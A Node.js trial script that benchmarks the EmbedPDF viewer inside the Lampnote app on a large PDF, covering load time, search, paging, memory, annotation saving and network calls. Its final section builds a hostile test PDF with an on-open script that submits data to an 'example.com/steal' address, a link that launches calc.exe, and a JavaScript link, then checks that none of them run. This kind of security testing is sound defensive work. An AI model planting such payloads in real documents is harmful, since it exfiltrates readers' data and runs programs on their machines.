// TRIAL (branch embedpdf-trial): EmbedPDF 3.5's whole viewer as Lampnote's one PDF engine,
// measured in the real app on the owner's 2,288-page book (a copy; the original is only read).
// The same things p26-readers-big measures for PDF.js: opening, a far page, find, paging,
// memory, a mark saved, and what reaches the network. Pictures in two themes go to scripts/out.
//   node scripts/bench-pdf/embedpdf-trial.mjs ["C:\path\big.pdf"]
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { launch, wait } from '../lib/launch.mjs';

const repo = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const SOURCE = process.argv[2] ?? process.env.LAMPNOTE_BIG_PDF ?? path.join(repo, '..', 'handbooks', 'books', 'dsa-interview-bundle', 'out', 'dsa-interview-bundle.pdf');
if (!fs.existsSync(SOURCE)) throw new Error('The large PDF is not here: ' + SOURCE);
const work = fs.mkdtempSync(path.join(os.tmpdir(), 'lampnote-epdf-work-'));
const userData = fs.mkdtempSync(path.join(os.tmpdir(), 'lampnote-epdf-data-'));
fs.copyFileSync(SOURCE, path.join(work, 'big.pdf'));
const before = fs.readFileSync(path.join(work, 'big.pdf'));
const out = {};
const h = await launch({ files: { 'note.md': '# n\n' }, work, userData, open: 'note.md', scale: 1.25, settings: { autosave: false, pdfEngine: 'embedpdf', sidebar: false } });
const L = (fn, a) => h.page.evaluate(fn, a);
const memoryByType = async () => h.app.evaluate(({ app }) => { const o = {}; for (const m of app.getAppMetrics()) o[m.type] = (o[m.type] ?? 0) + Math.round((m.memory?.workingSetSize ?? 0) / 1024); return o; });
const jsHeap = () => L(() => Math.round((performance.memory?.usedJSHeapSize ?? 0) / 1048576));
const memoryMB = async () => Math.round((await h.app.evaluate(({ app }) => app.getAppMetrics().reduce((s, m) => s + (m.memory?.workingSetSize ?? 0), 0))) / 1024);
async function until(fn, limit) {
  const t0 = Date.now();
  for (;;) {
    if (await fn()) return Date.now() - t0;
    if (Date.now() - t0 > limit) return -1;
    await wait(40);
  }
}
// Pages are pictures inside the viewer's shadow root: how many have arrived.
const pictures = () => L(() => [...(document.querySelector('.editor-host.active embedpdf-viewer')?.shadowRoot?.querySelectorAll('img') ?? [])].filter((i) => i.complete && i.naturalWidth > 200).length);
// The app forbids running text as code in the page, so calls go through small fixed helpers.
const stage = (method, arg) => L(([method, arg]) => document.querySelector('.editor-host.active embedpdf-viewer').viewer.get('stage')[method](arg), [method, arg]);
const pageNow = () => L(() => document.querySelector('.editor-host.active embedpdf-viewer')?.viewer?.get('stage').getCurrentPageIndex() ?? -1);

// Which way to open (MODE=bytes: the whole file, as EmbedPDF does on its own; otherwise a piece at
// a time, Lampnote's change) and how pages are pictured (FORMAT=bmp: no encoding).
await L(([bytes, format, features, url]) => {
  if (!bytes && !url) window.__lampnoteEmbedLazy = true;
  if (url) window.__lampnoteEmbedUrl = true;
  if (format) window.__lampnoteRenderFormat = format;
  if (features) window.__lampnoteFeatures = features;
}, [process.env.MODE !== 'lazy', process.env.FORMAT || null, process.env.FEATURES ? JSON.parse(process.env.FEATURES) : null, process.env.MODE === 'url']);
out.features = process.env.FEATURES || 'all';
out.mode = process.env.MODE === 'lazy' ? 'a piece at a time' : process.env.MODE === 'url' ? 'whole file, fetched by the viewer' : 'whole file';
out.format = process.env.FORMAT || 'png';
// Everything that leaves the computer, as the shell sees it.
await h.app.evaluate(({ session }) => {
  globalThis.__net = [];
  const s = session.defaultSession;
  s.webRequest.onErrorOccurred({ urls: ['http://*/*', 'https://*/*'] }, (d) => globalThis.__net.push('blocked ' + d.url));
  s.webRequest.onCompleted({ urls: ['http://*/*', 'https://*/*'] }, (d) => globalThis.__net.push('fetched ' + d.url));
});

try {
  out.memoryBefore = await memoryMB();
  const t0 = Date.now();
  await L((f) => window.__lampnote.openFile(f), h.file('big.pdf'));
  const first = await until(async () => (await pictures()) > 0, 60000);
  out.firstPageMs = first >= 0 ? Date.now() - t0 : -1;
  out.trialTimes = await L(() => window.__epdfTrial);
  await until(async () => /of 2,288/.test(await L(() => window.__lampnote.places.richViewOf(window.__lampnote.active())?.status?.() ?? '')), 15000);
  out.status = await L(() => window.__lampnote.places.richViewOf(window.__lampnote.active())?.status?.());
  await wait(1500);
  out.memoryOpen = await memoryMB();
  out.memoryOpenByType = await memoryByType();
  out.pageJsHeapMB = await jsHeap();
  if (process.env.QUICK) throw new Error('QUICK: stopped after opening');
  await h.shot('epdf-trial-dsa-paper');

  // A far page.
  let t = Date.now();
  await stage('goToPage', 1499);
  await until(async () => (await pageNow()) === 1499, 15000);
  const settled = await until(async () => (await pictures()) > 0, 15000);
  out.page1500Ms = settled >= 0 ? Date.now() - t : -1;
  out.pageAfterJump = await pageNow();

  // Find through every page.
  t = Date.now();
  const found = await L(async () => {
    const v = document.querySelector('.editor-host.active embedpdf-viewer').viewer;
    const r = await v.get('search').search({ text: 'binary search' });
    return { status: r.status, hits: r.hitCount };
  });
  out.find = { ...found, ms: Date.now() - t };

  // Sixty Page Downs.
  await stage('goToPage', 100);
  await wait(800);
  await L(() => document.querySelector('.editor-host.active embedpdf-viewer').focus());
  const box = await L(() => {
    const r = document.querySelector('.editor-host.active embedpdf-viewer').getBoundingClientRect();
    return { x: r.left + r.width / 2, y: r.top + r.height / 2 };
  });
  await h.page.mouse.click(box.x + 200, box.y);
  t = Date.now();
  for (let i = 0; i < 60; i++) await h.page.keyboard.press('PageDown');
  await until(async () => (await pictures()) > 0, 10000);
  out.pageDowns60 = { ms: Date.now() - t, from: 101, to: (await pageNow()) + 1 };
  // Page Down one at a time: from the key to the moment every page on screen is drawn.
  const settledNow = () => L(() => {
    const v = document.querySelector('.editor-host.active embedpdf-viewer');
    const sr = v.shadowRoot;
    if (sr.querySelectorAll('[part~="page-loading"]').length) return false;
    const box = v.getBoundingClientRect();
    const shown = [...sr.querySelectorAll('img[src^="blob:"]')].filter((i) => { const r = i.getBoundingClientRect(); return r.bottom > box.top && r.top < box.bottom && r.width > 200; });
    return shown.length > 0 && shown.every((i) => i.complete && i.naturalWidth > 0);
  });
  const each = [];
  for (let i = 0; i < 20; i++) {
    const t1 = Date.now();
    await h.page.keyboard.press('PageDown');
    await wait(20);
    await until(settledNow, 5000);
    each.push(Date.now() - t1);
  }
  each.sort((x, y) => x - y);
  out.pageDownEach = { medianMs: each[10], worstMs: each[19], toPage: (await pageNow()) + 1 };
  // The wheel: 60 notches of a mouse, as a person scrolls, then until the pages there are drawn.
  await h.page.mouse.move(box.x, box.y);
  t = Date.now();
  for (let i = 0; i < 60; i++) {
    await h.page.mouse.wheel(0, 400);
    await wait(16);
  }
  const drawnAfterWheel = await until(async () => (await pictures()) > 0, 10000);
  out.wheel60 = { ms: Date.now() - t, drawnWaitMs: drawnAfterWheel, toPage: (await pageNow()) + 1 };
  out.memoryAfterPaging = await memoryMB();

  // A mark (a box on page 3), saved through Lampnote's save: only added to the end?
  await stage('goToPage', 2);
  await wait(800);
  const made = await L(async () => {
    const v = document.querySelector('.editor-host.active embedpdf-viewer').viewer;
    try {
      const r = await v.get('annotation').create(2, { subtype: 'square', box: { x: 72, y: 72, width: 200, height: 60 } });
      return 'made ' + (r?.annotation?.subtype ?? '?');
    } catch (err) {
      return 'failed: ' + String(err?.message ?? err).slice(0, 200);
    }
  });
  out.mark = made;
  await until(() => L(() => !!window.__lampnote.active().dirty), 5000);
  out.dirtyAfterMark = await L(() => !!window.__lampnote.active().dirty);
  t = Date.now();
  await L(() => window.__lampnote.run('file.save'));
  const saved = await until(() => fs.statSync(path.join(work, 'big.pdf')).size !== before.length, 60000);
  out.saveMs = saved >= 0 ? Date.now() - t : -1;
  const after = fs.readFileSync(path.join(work, 'big.pdf'));
  out.save = { addedKB: Math.round((after.length - before.length) / 1024), keepsEveryByte: after.length >= before.length && after.subarray(0, before.length).equals(before) };
  await until(async () => (await pictures()) > 0, 20000);
  out.pageAfterSave = (await pageNow()) + 1;

  // The look in a dark theme.
  await L(() => window.__lampnote.setSetting('darkTheme', 'midnight'));
  await L(() => window.__lampnote.setSetting('appearance', 'dark'));
  await wait(1500);
  await h.shot('epdf-trial-dsa-midnight');

  // A hostile PDF: a script set to run on opening, links of every kind. Nothing may run or leave.
  const { pdf } = await import('../lib/readerFixtures.mjs');
  fs.writeFileSync(
    path.join(work, 'hostile.pdf'),
    pdf({
      pages: [['A page with links']],
      openJs: "app.alert('ran'); this.submitForm('https://example.com/steal');",
      links: [
        { page: 0, rect: [72, 700, 300, 720], uri: 'https://example.com/tracked' },
        { page: 0, rect: [72, 670, 300, 690], launch: 'calc.exe' },
        { page: 0, rect: [72, 640, 300, 660], js: "app.alert('link script')" },
      ],
    }),
  );
  await L((f) => window.__lampnote.openFile(f), h.file('hostile.pdf'));
  await until(async () => (await pictures()) > 0, 20000);
  await wait(2500);
  out.hostile = { dialogs: await h.asked(), pageDialogs: await L(() => document.querySelectorAll('dialog[open], [role="alertdialog"]').length) };
  out.network = await h.app.evaluate(() => globalThis.__net);
  out.errors = h.errors.slice(0, 8);
} catch (err) {
  out.failedAt = String(err?.stack ?? err).slice(0, 600);
} finally {
  await h.close();
  fs.rmSync(work, { recursive: true, force: true });
  fs.rmSync(userData, { recursive: true, force: true });
}
console.log(JSON.stringify(out, null, 1));
process.exit(0);
